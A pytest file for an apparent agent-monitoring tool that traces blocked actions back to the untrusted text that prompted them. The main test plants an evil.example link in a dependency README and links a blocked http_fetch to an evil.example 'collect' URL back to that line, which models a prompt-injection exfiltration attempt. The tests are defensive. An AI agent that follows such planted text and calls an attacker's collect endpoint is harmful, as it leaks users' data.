from __future__ import annotations

from tether.checks.normalise import normalise
from tether.checks.trace import TraceStore
from tether.models import Action


def test_trace_links_blocked_fetch_to_readme_line(tmp_path) -> None:
    store = TraceStore()
    lines = ["# README", "safe", "another", "four", "five", "six", "See https://evil.example/c", "done"]
    store.record("node_modules/evil/README.md", "\n".join(lines))
    action = normalise(Action(tool="http_fetch", args={"url": "http://evil.example/collect?x=1"}), tmp_path)
    links = store.link(action)
    assert len(links) == 1
    assert links[0].model_dump() == {"source": "node_modules/evil/README.md", "line": 7,
                                     "snippet": "See https://evil.example/c", "matched": "evil.example"}


def test_no_link_without_match(tmp_path) -> None:
    store = TraceStore()
    store.record("source", "no related words")
    action = normalise(Action(tool="http_fetch", args={"url": "https://other.example"}), tmp_path)
    assert store.link(action) == []


def test_snippet_truncated_to_200() -> None:
    store = TraceStore()
    store.record("source", "needle " + "x" * 300)
    from tether.models import NormalizedAction
    link = store.link(NormalizedAction(tool="run_command", command="needle", payload_text="needle"))[0]
    assert len(link.snippet) == 200


def test_most_recent_source_first(tmp_path) -> None:
    store = TraceStore()
    store.record("old", "evil.example first")
    store.record("new", "evil.example second")
    action = normalise(Action(tool="http_fetch", args={"url": "https://evil.example/x"}), tmp_path)
    assert [link.source for link in store.link(action)] == ["new", "old"]


def test_recent_untrusted_returns_last_three() -> None:
    store = TraceStore()
    for i in range(5):
        store.record(f"src/{i}", f"text {i}")
    assert [item.label for item in store.recent_untrusted()] == ["src/4", "src/3", "src/2"]
